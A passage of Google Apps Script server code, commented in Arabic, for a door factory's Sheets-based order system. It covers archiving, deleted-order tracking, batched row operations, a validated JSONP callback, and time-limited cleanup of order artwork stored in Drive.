      sh.getRange(i + 2, COL_ARCHIVED).setValue('Y');
      var upd = vals[i][COL_UPDATED - 1];
      if (upd) sh.getRange(i + 2, COL_ARCHIVED_AT).setValue(upd);   // تاريخ التسليم = تاريخ الأرشفة
      n++;
    }
  }
  return n;
}
function archiveMaintenance_() {   // مرة في اليوم كحد أقصى، ومش بتوقّف أي نداء لو فشلت
  var props = PropertiesService.getScriptProperties();
  var now = Date.now();
  var lastP = Number(props.getProperty('ARCHIVE_MAINT_AT') || 0);
  if (now - lastP < 20 * 60 * 60 * 1000) return { ran: false };
  props.setProperty('ARCHIVE_MAINT_AT', String(now));
  var res = { ran: true };
  try {
    if (!props.getProperty('ARCHIVE_PURGE_START')) props.setProperty('ARCHIVE_PURGE_START', String(now));
    if (props.getProperty('ARCHIVE_BACKFILL_DONE') !== '1') {
      props.setProperty('ARCHIVE_BACKFILL_DONE', '1');
      res.backfilled = backfillDeliveredArchive_();
    }
    var p = purgeOldArchived_();
    res.purged = p.purged; res.skippedNoDate = p.skippedNoDate;
  } catch (eM) { try { logError_(eM); } catch (eL) {} }
  return res;
}

// ===== سجل الطلبات المحذوفة من المصنع (v327) =====
// ⚠️ العميل كان بيفضل شايف الطلب في «تابع طلبك» بعد ما المصنع يحذفه: الطلب مش
// بيرجع في قايمة السيرفر، لكن التطبيق مايقدرش يفرّق بين «اتحذف» و«لسه ماوصلش».
// دلوقتي كل حذف بيتسجّل هنا (رقم الطلب + آخر ٩ أرقام من الموبايل)، و action=list
// بالموبايل بيرجّع `deleted` بالأرقام دي عشان التطبيق يشيلها من عند العميل.
var SHEET_DELETED327_ = 'Deleted_Orders';
var DELETED327_KEEP_DAYS_ = 90;
function recordDeleted327_(pairs) {
  try {
    if (!pairs || !pairs.length) return;
    var ss = SpreadsheetApp.getActiveSpreadsheet();
    var sh = ss.getSheetByName(SHEET_DELETED327_);
    if (!sh) {
      sh = ss.insertSheet(SHEET_DELETED327_);
      sh.appendRow(['Order ID', 'Phone', 'Deleted At']);
      sh.setFrozenRows(1);
    }
    var now = new Date(), rows = [];
    for (var i = 0; i < pairs.length; i++) {
      var d9 = digitsOnly_(pairs[i][1] || '').slice(-9);
      rows.push([String(pairs[i][0]), 'p' + d9, now]);   // «p» عشان الشيت ما يحوّلهاش لرقم
    }
    sh.getRange(sh.getLastRow() + 1, 1, rows.length, 3).setValues(rows);
  } catch (eRD) { try { logError_(eRD); } catch (eL) {} }   // السجل مش لازم يوقّف الحذف نفسه
}
function readDeleted327_(phone9) {
  try {
    if (!phone9) return [];
    var sh = SpreadsheetApp.getActiveSpreadsheet().getSheetByName(SHEET_DELETED327_);
    if (!sh) return [];
    var last = sh.getLastRow();
    if (last < 2) return [];
    var from = Math.max(2, last - 999);                 // آخر ألف حذف كفاية
    var vals = sh.getRange(from, 1, last - from + 1, 3).getValues();
    var cutoff = Date.now() - DELETED327_KEEP_DAYS_ * 86400000;
    var key = 'p' + String(phone9), out = [];
    for (var i = 0; i < vals.length; i++) {
      if (String(vals[i][1]) !== key) continue;
      var t = vals[i][2] instanceof Date ? vals[i][2].getTime() : 0;
      if (t && t < cutoff) continue;
      out.push(String(vals[i][0]));
    }
    return out;
  } catch (eRD2) { return []; }
}

function findRow_(sh, id) {
  var last = sh.getLastRow();
  if (last < 2) return -1;
  var ids = sh.getRange(2, 1, last - 1, 1).getValues();
  for (var i = 0; i < ids.length; i++) {
    if (String(ids[i][0]) === String(id)) return i + 2;
  }
  return -1;
}

// ⚠️ كانت بتمسح سطر سطر: طلب فيه ٢٠ سطر = ٢٠ نداء لـ Sheets، وكل نداء وقته
// محسوب. ده على المسار اللي بيتعمل مع كل حفظ طلب (بنمسح القديم قبل ما نكتب
// الجديد)، وهو نفس المسار اللي بيبطّأ الطلبات الكبيرة لحد ما الطلب يفشل.
// سطور الطلب الواحد بتتكتب مع بعض فبتبقى متجاورة، فبنمسحها ككتلة واحدة:
// طلب ٢٠ سطر بقى نداء واحد بدل ٢٠.
// بيرجّع سطور طلب معيّن من تبويب الأصناف من غير ما يقرا الشيت كله.
// ⚠️ ده كان أكبر سبب بطء في شاشة المصنع: كل نداء (جلب الأصناف، المعاينة،
// أي تعديل على صنف) كان بيقرا **كل أعمدة كل السطور** في تبويب Order_Items
// عشان يطلّع ١٥ سطر بتاعة طلب واحد. مع آلاف السطور دي ثواني على كل ضغطة،
// وبتزيد كل ما الشغل يكبر.
// دلوقتي: نقرا عمود المعرّف لوحده (عمود واحد = قراية رخيصة)، وبعدين نقرا
// سطور الطلب نفسها بس — وهي متجاورة عادةً فبتبقى قراية واحدة.
// بتحوّل صفوف الشيت لأصناف زي ما التطبيق مستنيها
// ⚠️ الأصناف بتتحدّد بترتيبها جوه الطلب (idx) — والترتيب ده بيتغيّر لو حد تاني
// حذف صنف أو ضاف صنف والشاشة عندك لسه القديمة. ساعتها التعديل أو الحذف بيقع
// على **صنف تاني** من غير ما حد ياخد باله. التطبيق بقى يبعت هوية الصنف
// (النوع + الكود + المقاس) مع رقمه، وبنتأكد إنها مطابقة قبل أي كتابة.
// (التطبيق القديم مش بيبعتها — ساعتها بنعدّي زي الأول عشان ما نكسّرش نسخة قديمة)
function itemMatches_(row, e) {
  var wantType = e.parameter.itype, wantCode = e.parameter.icode, wantSize = e.parameter.isize;
  if (wantType === undefined && wantCode === undefined && wantSize === undefined) return true;
  if (wantType !== undefined && String(row[3] || '') !== String(wantType)) return false;
  // ⚠️ التطبيق بيطبّع الأكواد القديمة (A015→A013) قبل ما يعرضها، فالكود اللي
  // بيبعته ممكن يكون الجديد والسطر في الشيت لسه بالقديم. من غير التطبيع هنا،
  // أي تعديل كمية أو حذف صنف على طلب قديم بيترفض بـ«الأصناف اتغيّرت».
  if (wantCode !== undefined && doorCode_(row[5]) !== doorCode_(wantCode)) return false;
  if (wantSize !== undefined && String(row[6] || '') !== String(wantSize)) return false;
  return true;
}
var ITEM_MOVED_ERR_ = 'الأصناف اتغيّرت من جهاز تاني — اعمل تحديث وجرّب تاني';

function itemsFromRows_(rows){
  var out = [];
  for (var i = 0; i < rows.length; i++) {
    var r = rows[i];
    out.push({
      type:      r[3],
      title:     r[4],
      code:      r[5],
      size:      r[6],
      included:  r[7],
      milling:   r[8],
      unit:      r[9],
      qty:       r[10],
      unitPrice: r[11],
      lineTotal: r[12],
      avail:     r[13] !== 'N',
      frame:     r[14] || '',
      dbror:     r[15] || '',
      frameHeight: r[16] || '',
      width:     r[17] || '',
      produced:  Number(r[18]) || 0,
      doorHeight: r[19] || '',
      forDoorWidth: r[20] || '',
      itemNote:  r[21] || '',
      received: Number(r[24]) || 0,   // «المستلم» (COL_ITEM_RECEIVED)
      engraveArt:r[23]||'',
      printArt:  r[22] || ''           // صورة الطباعة (COL_ITEM_PRINTART)
    });
  }
  return out;
}

function itemRowsFor__orig_(sh, id){
  var m = itemRowsForMany_(sh, [id]);
  return m[String(id)] || { rows: [], rowNums: [] };
}

// نفس الفكرة لأكتر من طلب مرة واحدة: بنقرا عمود المعرّف **مرة واحدة** للكل،
// وبعدين بنقرا الكتل المطلوبة بس. المعاينة لعميل عنده ١٠ طلبات بقت قراية
// واحدة للعمود بدل ١٠.
function itemRowsForMany_(sh, ids){
  var out = {};
  for (var k = 0; k < ids.length; k++) out[String(ids[k])] = { rows: [], rowNums: [] };
  var last = sh.getLastRow();
  if (last < 2) return out;
  var col = sh.getRange(2, 1, last - 1, 1).getValues();
  var i = 0;
  while (i < col.length) {
    var key = String(col[i][0]);
    if (!(key in out)) { i++; continue; }
    var start = i;
    while (i < col.length && String(col[i][0]) === key) i++;
    var count = i - start;
    var block = sh.getRange(start + 2, 1, count, HEAD_ITEMS.length).getValues();
    for (var j = 0; j < count; j++) {
      out[key].rows.push(block[j]);
      out[key].rowNums.push(start + 2 + j);
    }
  }
  return out;
}

// مسح أصناف أكتر من طلب في مرور واحد.
// ⚠️ زرار «مسح المسلّم» كان بينده clearItemRows_ لكل طلب لوحده — يعني قراية
// لعمود المعرّف لكل طلب. مع ١٠٠ طلب مسلّم دي ١٠٠ قراية + مسح، وممكن توصل
// لحد وقت التنفيذ في جوجل ويقف نص الشغل. دلوقتي: قراية واحدة ومسح بالكتل.
function clearItemRowsMany_(sh, ids) {
  var want = {};
  for (var k = 0; k < ids.length; k++) want[String(ids[k])] = true;
  var last = sh.getLastRow();
  if (last < 2) return;
  var col = sh.getRange(2, 1, last - 1, 1).getValues();
  var i = col.length - 1;
  while (i >= 0) {
    if (!want[String(col[i][0])]) { i--; continue; }
    var end = i;
    while (i >= 0 && want[String(col[i][0])]) i--;
    var start = i + 1;
    sh.deleteRows(start + 2, end - start + 1);
  }
}

// بترجّع عدد السطور اللي اتمسحت فعلاً — الحذف بيستعمله عشان يعرف
// إذا كان الطلب موجود في الشيت أصلاً ولا لأ
function clearItemRows_(sh, id) {
  var last = sh.getLastRow();
  if (last < 2) return 0;
  var ids = sh.getRange(2, 1, last - 1, 1).getValues();
  var key = String(id);
  var done = 0;
  // من تحت لفوق عشان أرقام السطور ما تتغيّرش وإحنا شغالين
  var i = ids.length - 1;
  while (i >= 0) {
    if (String(ids[i][0]) !== key) { i--; continue; }
    var end = i;                                  // آخر سطر في الكتلة
    while (i >= 0 && String(ids[i][0]) === key) i--;
    var start = i + 1;                            // أول سطر فيها
    sh.deleteRows(start + 2, end - start + 1);
    done += end - start + 1;
  }
  return done;
}

function json(obj) {
  return ContentService
    .createTextOutput(JSON.stringify(obj))
    .setMimeType(ContentService.MimeType.JSON);
}

// لو التطبيق بعت callback بنرد JSONP — ده بيتخطّى مشاكل CORS خالص
// ⚠️ ثغرة كانت هنا: اسم الدالة اللي جاي في الرابط (callback) كان بيتحط في الرد
// زي ما هو من غير أي فحص، والرد بيترجع كـ JavaScript. يعني حد يبعت رابط فيه
// callback=<أي كود> والسيرفر بتاعنا يرجّع الكود ده منفّذ. التطبيق بيبعت أسماء
// شكلها ثابت (wpcb...)، فبنقبل الشكل ده بس: حروف وأرقام و_ و$ يبدأوا بحرف.
var CB_OK_ = /^[A-Za-z_$][A-Za-z0-9_$]{0,63}$/;
function reply(obj, cb) {
  if (cb) {
    if (!CB_OK_.test(String(cb))) return json({ ok: false, error: 'callback غير صالح' });
    return ContentService
      .createTextOutput(cb + '(' + JSON.stringify(obj) + ')')
      .setMimeType(ContentService.MimeType.JAVASCRIPT);
  }
  return json(obj);
}

// ⚠️ تبويب الأخطاء كان بيكبر للأبد. أي مشكلة متكررة (نت بيقطع، محاولة غلط
// بتتعاد) بتكتب سطر جديد كل مرة، والشيت بيتقل من غير ما حد يبصله. وحد الخلايا
// في جوجل شيت مشترك بين كل التبويبات — يعني ممكن يزاحم الطلبات نفسها.
// بنسيب آخر ERR_KEEP_ سطر بس.
var ERR_KEEP_ = 500;
function logError_(err) {
  try {
    var ss = SpreadsheetApp.getActiveSpreadsheet();
    var sh = ss.getSheetByName(SHEET_ERRORS);
    if (!sh) {
      sh = ss.insertSheet(SHEET_ERRORS);
      sh.setRightToLeft(false);
      sh.appendRow(['Timestamp', 'Error']);
      sh.setFrozenRows(1);
    }
    sh.appendRow([new Date(), String(err && err.stack ? err.stack : err)]);
    // تنظيف: بنمسح الأقدم لما نعدّي الحد (مسح واحد مجمّع، مش سطر سطر)
    var last = sh.getLastRow();
    if (last > ERR_KEEP_ + 1) sh.deleteRows(2, last - ERR_KEEP_ - 1);
  } catch (e) {}
}


function testOrder() {
  saveOrder_({
    id: 'W-TEST-1',
    ts: Date.now(),
    name: 'Test Distributor',
    phone: '01000000000',
    region: 'Tanta',
    warehouse: 'مصنع إنشاص',
    total: 11623.64,
    msg: 'Test message',
    items: [
      { kind: 'door', title: 'باب WPC A05 — بني', titleEn: 'WPC Door A05 - Brown',
        code: 'A05', sizeTxt: '90 سم', sizeEn: '90 cm', unitPrice: 5400, qty: 2,
        frame: 10, dbror: '6×9', mill: 'smart', millAr: 'سمارت', millEn: 'Smart' },
      { kind: 'frame', key: 'حلق15', spec: '15 سم', title: 'حلق باب 15 سم — عود 2.15 م',
        titleEn: 'Door Frame 15 cm - 2.15m rod', price: 309.90, qty: 2 },
      { kind: 'bror', key: 'برور6×9', spec: '6×9', title: 'برور 6×9 — عود 2.15 م',
        titleEn: 'Bror 6x9 - 2.15m rod', price: 170.84, qty: 1 },
      { kind: 'acc', title: 'جوان', titleEn: 'Gasket', price: 6, qty: 5.5, unit: 'متر' }
    ]
  });
}

/* Private artwork retention. Order and catalogue rows are never deleted here. */
var ART_KEEP_MS_ = 72*60*60*1000;
var ART_ORPHAN_MS_ = 24*60*60*1000;
function artDateMs_(v){var n=v instanceof Date?v.getTime():Number(v);return isFinite(n)&&n>0?n:0;}
function artBook_(){
  var id=PropertiesService.getScriptProperties().getProperty('ART_SPREADSHEET_ID');
  var ss=id?SpreadsheetApp.openById(id):SpreadsheetApp.getActiveSpreadsheet();
  if(!ss)throw new Error('Artwork spreadsheet is not configured');return ss;
}
function artState_(orderId){
  if(!artOrderValid_(orderId))return {row:-1,completed:0,purged:0};
  var sh=artBook_().getSheetByName(SHEET_ORDERS),r=sh?findRow_(sh,orderId):-1;
  if(r<2)return {row:-1,completed:0,purged:0};
  var v=sh.getRange(r,COL_ART_COMPLETED,1,2).getValues()[0];
  return {row:r,completed:artDateMs_(v[0]),purged:artDateMs_(v[1]),sheet:sh};
}
function artExpired_(orderId){var s=artState_(orderId);return !!s.purged||!!s.completed&&Date.now()>=s.completed+ART_KEEP_MS_;}
function artOrderHasImages_(orderId){
  var sh=artBook_().getSheetByName(SHEET_ITEMS);if(!sh)return false;
  var rows=itemRowsFor_(sh,orderId).rows;
  for(var i=0;i<rows.length;i++)if(rows[i][22]||rows[i][23])return true;return false;
}
function artStatusTransition_(sh,r,id,oldStatus,newStatus,validateOnly){
  if(!artOrderHasImages_(id))return;
  var values=sh.getRange(r,COL_ART_COMPLETED,1,2).getValues()[0],t=artDateMs_(values[0]);
  var expired=artDateMs_(values[1])||t&&Date.now()>=t+ART_KEEP_MS_;
  if(newStatus==='Delivered'&&!t)throw new Error('سجّل جاهز للتحميل أولًا لبدء مدة حفظ تصميمات الطلب');
  if(validateOnly)return;
  if(expired)return; // Reopening is not a way to resurrect an expired design.
  if(newStatus==='Ready'&&!t)sh.getRange(r,COL_ART_COMPLETED).setValue(new Date());
  else if(newStatus!==oldStatus&&['New','Received','In Progress'].indexOf(newStatus)>=0&&t)sh.getRange(r,COL_ART_COMPLETED).setValue('');
}
function artworkStatusEdited(e){
  if(!e||!e.range)return;
  var range=e.range,sh=range.getSheet();
  if(sh.getName()!==SHEET_ORDERS||range.getColumn()>COL_STATUS||range.getLastColumn()<COL_STATUS)return;
  var lock=LockService.getScriptLock();perfWait_(lock,20000);
  try{
    var first=Math.max(2,range.getRow()),last=range.getLastRow();
    for(var r=first;r<=last;r++){
      var id=String(sh.getRange(r,1).getValue()||''),status=String(sh.getRange(r,COL_STATUS).getValue()||'');
      artStatusTransition_(sh,r,id,String(e.oldValue||''),status);
    }
  }finally{lock.releaseLock();}
}
// Exact legacy labels observed in the bound production sheets on 2026-11-22.
// The stored rows already use the current fixed positions. Never rename, move,
// or rewrite existing headers/data here. Reject any unrecognized label block.
function artLegacyHeaderSpan_(name,head){
  var first,labels;
  if(name===SHEET_ORDERS){
    first=8;labels=['Total Amount','Status','Message','','','',''];
  }else if(name===SHEET_ITEMS){
    first=7;labels=['Frame (with door)','Metres','Qty','Unit Price','Line Total',''];
  }else return null;
  for(var i=0;i<labels.length;i++)if(String(head[first+i]||'')!==labels[i])return null;
  return {first:first,last:first+labels.length};
}
// The old labels alone must not authorize a genuinely old/reordered data layout.
// Read only the ID and the positional discriminator columns. No writes/logged IDs.
function artValidateLegacyRows_(name,sh){
  var n=sh.getLastRow()-1;if(n<1)return 0;
  var ids=sh.getRange(2,1,n,1).getValues();
  var isOrders=name===SHEET_ORDERS;
  var vals=sh.getRange(2,isOrders?COL_TOTAL_RODS:10,n,isOrders?3:2).getValues();
  var statuses=['New','Received','In Progress','Ready','Delivered'],checked=0;
  for(var i=0;i<n;i++){
    var id=String(ids[i][0]||''),v=vals[i],occupied=false;
    for(var j=0;j<v.length;j++)if(v[j]!==''&&v[j]!==null)occupied=true;
    if(!id&&!occupied)continue;
    var valid=!!id;
    if(isOrders){
      valid=valid&&statuses.indexOf(String(v[2]||''))>=0&&statuses.indexOf(String(v[1]||''))<0;
    }else{
      var unit=String(v[0]===null?'':v[0]).trim();
      valid=valid&&!!unit&&!isFinite(Number(unit))&&v[1]!==''&&v[1]!==null&&isFinite(Number(v[1]));
    }
    if(!valid)throw new Error('Legacy data layout mismatch: '+name+' row '+(i+2));
    checked++;
  }
  return checked;
}
function artworkPreflight(){
  var ss=SpreadsheetApp.getActiveSpreadsheet();if(!ss)throw new Error('Open the bound spreadsheet project');
  var specs=[[SHEET_ORDERS,HEAD_ORDERS,25],[SHEET_ITEMS,HEAD_ITEMS,22]],result={spreadsheetUrl:ss.getUrl(),sheets:[]};
  for(var i=0;i<specs.length;i++){
    var spec=specs[i],sh=ss.getSheetByName(spec[0]);if(!sh)throw new Error('Required order sheet missing');
    var last=sh.getLastColumn(),head=sh.getRange(1,1,1,Math.max(last,spec[2])).getValues()[0];
    var legacy=artLegacyHeaderSpan_(spec[0],head);
    for(var c=0;c<head.length;c++){
      var knownLegacy=legacy&&c>=legacy.first&&c<legacy.last;
      if(c<spec[2]&&String(head[c])!==String(spec[1][c])&&!knownLegacy)throw new Error('Existing header mismatch: '+spec[0]+' column '+(c+1));
      if(c>=spec[2]&&head[c]&&String(head[c])!==String(spec[1][c]||''))throw new Error('Unexpected occupied column: '+spec[0]+' column '+(c+1));
    }
    var checked=legacy?artValidateLegacyRows_(spec[0],sh):0;
    result.sheets.push({name:spec[0],columns:last,rows:Math.max(0,sh.getLastRow()-1),headers:head,legacyLabels:!!legacy,legacyRowsChecked:checked});
  }
  Logger.log(JSON.stringify(result));return result;
}
function configureArtworkRetention(){
  artworkPreflight(); // Validation precedes schema, folder and trigger changes.
  var ss=SpreadsheetApp.getActiveSpreadsheet(),props=PropertiesService.getScriptProperties();
  props.setProperty('ART_SPREADSHEET_ID',ss.getId());
  // The existing Orders grid ends at Z. Add only the trailing capacity needed
  // for the approved new fields; leave every original column/cell in place.
  var specs=[[SHEET_ORDERS,HEAD_ORDERS],[SHEET_ITEMS,HEAD_ITEMS]];
  for(var si=0;si<specs.length;si++){
    var target=ss.getSheetByName(specs[si][0]),max=target.getMaxColumns();
    if(max<specs[si][1].length)target.insertColumnsAfter(max,specs[si][1].length-max);
  }
  sheet_(SHEET_ORDERS,HEAD_ORDERS);sheet_(SHEET_ITEMS,HEAD_ITEMS);
  var folder=artPrivateFolder_();
  var canary=folder.createFile(Utilities.newBlob('Artwork setup check','text/plain','WPC_ART_SETUP_VERIFY'));
  canary.setDescription('WPC_ART_SETUP_V1');
  artPermanentlyRemove_(canary.getId(),'WPC_ART_SETUP_VERIFY','WPC_ART_SETUP_V1',folder.getId());
  var triggers=ScriptApp.getProjectTriggers(),hourly=0,edit=0;
  for(var i=0;i<triggers.length;i++){
    if(triggers[i].getHandlerFunction()==='cleanupOrderArtwork')hourly++;
    if(triggers[i].getHandlerFunction()==='artworkStatusEdited')edit++;
  }
  if(hourly>1||edit>1)throw new Error('Duplicate artwork triggers need review');
  if(!hourly)ScriptApp.newTrigger('cleanupOrderArtwork').timeBased().everyHours(1).create();
  if(!edit)ScriptApp.newTrigger('artworkStatusEdited').forSpreadsheet(ss).onEdit().create();
  props.setProperty('ART_RETENTION_POLICY','READY_72H_PERMANENT_V1');
  Logger.log(JSON.stringify({ok:true,policy:'Ready + 72 hours, hourly permanent cleanup',privateFolderId:folder.getId(),spreadsheetUrl:ss.getUrl(),hourlyTrigger:true,statusEditTrigger:true}));
}
function artDriveRequest_(id,method){
  var url='https://www.googleapis.com/drive/v3/files/'+encodeURIComponent(id);
  if(method==='get')url+='?fields=id,name,mimeType,parents,ownedByMe,description,trashed';
  return UrlFetchApp.fetch(url,{method:method,headers:{Authorization:'Bearer '+ScriptApp.getOAuthToken()},muteHttpExceptions:true});
}
function artPermanentlyRemove_(id,name,description,folderId){
  var res=artDriveRequest_(id,'get'),code=res.getResponseCode();
  if(code===404)return; // Idempotent recovery after a partially completed cleanup.
  if(code!==200)throw new Error('Artwork metadata check failed ('+code+')');
  var m=JSON.parse(res.getContentText());
  if(!m.ownedByMe||m.mimeType==='application/vnd.google-apps.folder'||m.name!==name||m.description!==description||!Array.isArray(m.parents)||m.parents.length!==1||m.parents[0]!==folderId)throw new Error('Artwork deletion scope check failed');
  var del=artDriveRequest_(id,'delete'),dc=del.getResponseCode();
  if(dc!==200&&dc!==204&&dc!==404)throw new Error('Artwork permanent deletion failed ('+dc+')');
}
function cleanupOrderArtwork_orig_(){
  var props=PropertiesService.getScriptProperties();
  if(props.getProperty('ART_RETENTION_POLICY')!=='READY_72H_PERMANENT_V1')throw new Error('Artwork retention is not configured');
  var lock=LockService.getScriptLock();perfWait_(lock,20000);
  var started=Date.now(),seen=0,deleted=0,failures=0,cursor='',iterator;
  try{
    var folder=artPrivateFolder_(),folderId=folder.getId(),token=props.getProperty('ART_CLEANUP_CURSOR');
    try{iterator=token?DriveApp.continueFileIterator(token):folder.getFiles();}catch(ex){iterator=folder.getFiles();}
    while(iterator.hasNext()&&seen<30&&Date.now()-started<240000){
      var registry=iterator.next(),name=registry.getName();
      if(!/^registry_[A-Za-z0-9_-]{1,60}_pa_[a-f0-9]{32}\.json$/.test(name))continue;
      seen++;
      try{
        var blob=registry.getBlob();if(blob.getBytes().length>8192)throw new Error('Invalid artwork registry size');
        var row=JSON.parse(blob.getDataAsString('UTF-8'));
        if(!Array.isArray(row)||!artOrderValid_(row[0])||!artRefValid_(row[1])||name!==artRegistryName_(row[0],row[1])||!artDateMs_(row[7]))throw new Error('Invalid artwork registry association');
        var state=artState_(row[0]),linked=artLinked_(row[0],row[1]);
        var expired=state.purged||state.completed&&Date.now()>=state.completed+ART_KEEP_MS_;
        var orphan=!linked&&Date.now()>=Number(row[7])+ART_ORPHAN_MS_;
        if(!expired&&!orphan)continue;
        var binding='WPC_ART_V1|'+row[0]+'|'+row[1]+'|';
        // Originals/previews first, registry last. A failure leaves enough state to retry.
        artPermanentlyRemove_(String(row[2]),row[1],binding+'original',folderId);
        artPermanentlyRemove_(String(row[3]),row[1]+'_preview',binding+'preview',folderId);
        if(expired&&state.row>=2&&!state.purged)state.sheet.getRange(state.row,COL_ART_PURGED).setValue(new Date());
        artPermanentlyRemove_(registry.getId(),name,binding+'registry',folderId);
        deleted++;
      }catch(err){failures++;} // Do not log image credentials, file IDs or file contents.
    }
    if(iterator.hasNext())cursor=iterator.getContinuationToken();
    props.setProperty('ART_CLEANUP_CURSOR',cursor);
    props.setProperty('ART_CLEANUP_LAST_RUN',String(Date.now()));
    props.setProperty('ART_CLEANUP_LAST_RESULT',JSON.stringify({checked:seen,deleted:deleted,failures:failures,more:!!cursor}));
    if(failures)throw new Error('Artwork cleanup needs review: '+failures+' record(s) failed; protected records remain for retry');
    return {ok:true,checked:seen,deleted:deleted,more:!!cursor};
  }finally{lock.releaseLock();}
}


// PRIVATE CANDIDATE, NOT DEPLOYED. Protect existing and partially written IDs
// across every legacy newOrder path. No trusted booleans from request payloads.
function assertLegacyCreate294__orig_(id){
 if(!LockService.getScriptLock().hasLock())throw Error('WRITE_LOCK_REQUIRED');
 var ss=SpreadsheetApp.getActiveSpreadsheet();
 var o=ss.getSheetByName(SHEET_ORDERS),i=ss.getSheetByName(SHEET_ITEMS);
 if(o&&findRow_(o,String(id))>0)throw Error('EXISTING_ORDER_READ_ONLY');
 if(i&&itemRowsFor_(i,String(id)).rows.length)throw Error('ORPHAN_ORDER_REQUIRES_REVIEW');
 var completed=ss.getSheetByName('Create_Receipts_V294');if(completed&&completed.getLastRow()>1&&completed.getRange(2,1,completed.getLastRow()-1,1).getValues().some(function(r){return String(r[0])===String(id);}))throw Error('COMPLETED_CREATE_REVIEW_ONLY');
 var l=ss.getSheetByName('Create_Intents_V1');
 if(l&&l.getLastRow()>1){var rows=l.getRange(2,1,l.getLastRow()-1,1).getValues();if(rows.some(function(r){return String(r[0])===String(id);}))throw Error('CLAIMED_ORDER_REQUIRES_RECEIPT');}
}

/* Match current custom item storage: size text WxH cm(custom), blank W and H0.
 * Standard item storage: width field, height field and width-only size text.
 */
function dimensionView294_(row){
 var custom=/\(custom\)/i.test(String(row[6])),match=String(row[6]).match(/^\s*(\d+(?:\.\d+)?)\s*x\s*(\d+(?:\.\d+)?)\s*cm\s*\(custom\)\s*$/i);
 if(custom&&!match)throw Error('CUSTOM_SIZE_FORMAT_REVIEW');
 return {sizeMode:custom?'custom':'standard',w:custom?Number(match[1]):Number(row[17])||0,doorHeight:custom?Number(match[2]):Number(row[19])||215};
}
function dimensionTarget294_(row,fields){
 var has=function(k){return Object.prototype.hasOwnProperty.call(fields,k);};
 if(!has('w')&&!has('doorHeight')&&!has('sizeMode'))return row.slice();
 var base=dimensionView294_(row),mode=has('sizeMode')?String(fields.sizeMode):base.sizeMode,w=has('w')?Number(fields.w):base.w,h=has('doorHeight')?Number(fields.doorHeight):base.doorHeight;
 if(['standard','custom'].indexOf(mode)<0||!isFinite(w)||!isFinite(h)||w<=0||h<=0||w>1000||h>1000)throw Error('INVALID_DIMENSION');
 var next=row.slice();
 if(mode==='custom'){next[6]=w+'x'+h+' cm (custom)';next[17]='';next[19]=0;}
 else {if([70,80,90,100].indexOf(w)<0)throw Error('CHOOSE_CUSTOM_SIZE');next[6]=w+' cm';next[17]=w;next[19]=h;}
 return next;
}
function sizeLabel294_(row){var d=dimensionView294_(row);return d.sizeMode==='custom'?d.w+'×'+d.doorHeight+' سم (مقاس خاص — مقاس الفتحة المعمارية)':d.w+' سم'+(d.doorHeight?' (ارتفاع '+d.doorHeight+' سم)':'');}

/* Private server-side plan builder for v206 layout. Not deployed or enabled.
 * Authorization, snapshot and lock are checked by prepareFactoryEdit294_.
 * Only existing Door lines. No new products, pricing, artwork, qty or deletion.
 */
function buildFactoryEditPlan294_(b,changes,env){
 var rows=b.items.map(function(x){return x.slice();}),stockDelta={},patches=[],seen={},appends=[],splits={};
 changes.forEach(function(ch){
  var idx=Number(ch.index),old=b.items[idx];
  if(!Number.isInteger(idx)||idx<0||!old||seen[idx])throw Error('INVALID_ITEM');seen[idx]=true;
  if(String(old[3])!=='Door')throw Error('DOOR_ONLY');
  if(env.hash(old)!==ch.expectedHash)throw Error('STALE_ITEM');
  var original=old,split=false,originalQty=Number(old[10])||0,produced=Number(old[18])||0;
  var dimensionNext=dimensionTarget294_(old,ch.fields);
  var wantsSpec=Object.keys(ch.fields).some(function(k){return k==='sizeMode'?String(old[6])!==String(dimensionNext[6]):k!=='note'&&String(ch.fields[k])!==String(old[({w:17,doorHeight:19,frame:14,frameHeight:16,dbror:15,millEn:8,printArt:22,engraveArt:23})[k]]);});
  if(wantsSpec&&produced>0){
   if(!Number.isInteger(originalQty)||!Number.isInteger(produced)||!isFinite(Number(old[11]))||!isFinite(Number(old[12])))throw Error('SPLIT_DATA_REVIEW_REQUIRED');
   if(produced>=originalQty)throw Error('NO_UNPRODUCED_QUANTITY');
   assertSplitServices294_(b,idx,ch.serviceAllocation||{});
   split=true;old=original.slice();old[10]=originalQty-produced;old[18]=0;old[12]=Math.round((Number(original[12])-Math.round(Number(old[11])*produced*100)/100)*100)/100;rows[idx]=old.slice();
  }
  var next=rows[idx],allowed={note:21,w:17,doorHeight:19,frame:14,frameHeight:16,dbror:15,millEn:8,printArt:22,engraveArt:23};
  Object.keys(ch.fields).forEach(function(k){
   if(k==='sizeMode'||k==='w'||k==='doorHeight')return;
   if(!Object.prototype.hasOwnProperty.call(allowed,k))throw Error('UNAPPROVED_FIELD');
   var v=ch.fields[k];
   if(k==='printArt'||k==='engraveArt'){if(!env.artworkAllowed||!env.artworkAllowed(idx,k,String(v)))throw Error('ART_STAGE_NOT_APPROVED');}
   if(['w','doorHeight','frameHeight','frame'].indexOf(k)>=0){v=Number(v);if(!isFinite(v)||v<0||(['w','doorHeight'].indexOf(k)>=0&&v<=0))throw Error('INVALID_DIMENSION');}
   else {v=String(v);if(v.length>1000)throw Error('INVALID_TEXT');}
   if(k==='frame'&&[0,10,15,20].indexOf(v)<0)throw Error('INVALID_FRAME');
   if(k!=='note'&&Number(old[18])>0&&String(old[allowed[k]])!==String(v))throw Error('PRODUCED_PART_DECISION_REQUIRED');
   next[allowed[k]]=v;
  });
  next[6]=dimensionNext[6];next[17]=dimensionNext[17];next[19]=dimensionNext[19];
  if(doorRowNeedsCut_(old[6],old[19])!==doorRowNeedsCut_(next[6],next[19])&&!env.cutApproved)throw Error('SERVICE_RECONCILIATION_REQUIRED');
  if(['frame','frameHeight','dbror'].some(function(k){return Object.prototype.hasOwnProperty.call(ch.fields,k);}))next[7]=[(next[14]?next[14]+' cm frame'+(next[16]?' (h:'+next[16]+'cm)':''):''),(next[15]?'bror '+next[15]:'')].filter(Boolean).join(' + ')+((next[14]||next[15])?' (included, no charge)':'');
  if(String(old[17])!==String(next[17])&&b.status!=='Delivered'&&b.status!=='Cancelled'){
   var code=env.doorCode(old[5]),q=Number(old[10])||0;
   if(String(old[17]||'').trim())stockDelta[code+'|'+String(old[17])]=(stockDelta[code+'|'+String(old[17])]||0)+q;
   if(String(next[17]||'').trim())stockDelta[code+'|'+String(next[17])]=(stockDelta[code+'|'+String(next[17])]||0)-q;
  }
  if(split){
   var made=original.slice();made[10]=produced;made[12]=Math.round(Number(made[11])*produced*100)/100;
